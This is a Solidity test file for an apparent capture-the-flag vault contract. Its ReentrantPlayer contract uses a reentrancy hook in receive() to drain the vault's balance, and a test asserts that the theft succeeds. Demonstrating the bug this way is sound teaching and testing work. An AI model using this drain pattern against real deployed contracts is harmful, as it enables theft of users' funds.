// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "../src/FlagVault.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
}

contract ReentrantPlayer {
    FlagVault private immutable vault;

    constructor(FlagVault target) {
        vault = target;
    }

    function attack() external payable {
        require(msg.value != 0, "fund the first withdrawal");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}

contract FlagVaultTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function testReentrancyWithdrawsMoreThanPlayerDeposited() external {
        vm.deal(address(this), 20 ether);
        FlagVault vault = new FlagVault{value: 10 ether}();
        ReentrantPlayer player = new ReentrantPlayer(vault);

        player.attack{value: 1 ether}();

        assert(address(vault).balance == 0);
        assert(address(player).balance == 11 ether);
        assert(vault.credit(address(player)) == 0);
    }

    function testEmptyVaultCannotBeWithdrawn() external {
        FlagVault vault = new FlagVault();
        (bool success,) = address(vault).call(abi.encodeCall(vault.withdraw, ()));
        assert(!success);
    }
}
